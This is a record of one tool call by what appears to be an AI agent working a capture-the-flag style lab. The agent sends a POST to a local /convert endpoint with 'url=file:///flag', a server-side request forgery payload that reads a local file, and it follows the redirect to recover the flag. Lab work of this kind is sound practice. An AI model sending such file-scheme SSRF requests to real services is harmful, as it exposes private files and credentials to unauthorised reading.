# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: file:///flag返回302(非错误)，需follow redirect查看flash消息中的文件内容

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察redirect后页面是否包含flag内容","directly_call_identifier":"follow_redirect_file_ssrF","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"url=file:///flag\u0026markdown_text=test","redirect-times":"1","show-request":"yes","timeout":"15","url":"http://127.0.0.1:32817/convert"},"human_readable_thought":"file:///flag返回302(非错误)，需follow redirect查看flash消息中的文件内容","identifier":"follow_redirect_file_flag","next_movements":[{"id":"ssrf_file_protocol","op":"doing"}],"server_name":"yakit"}
```

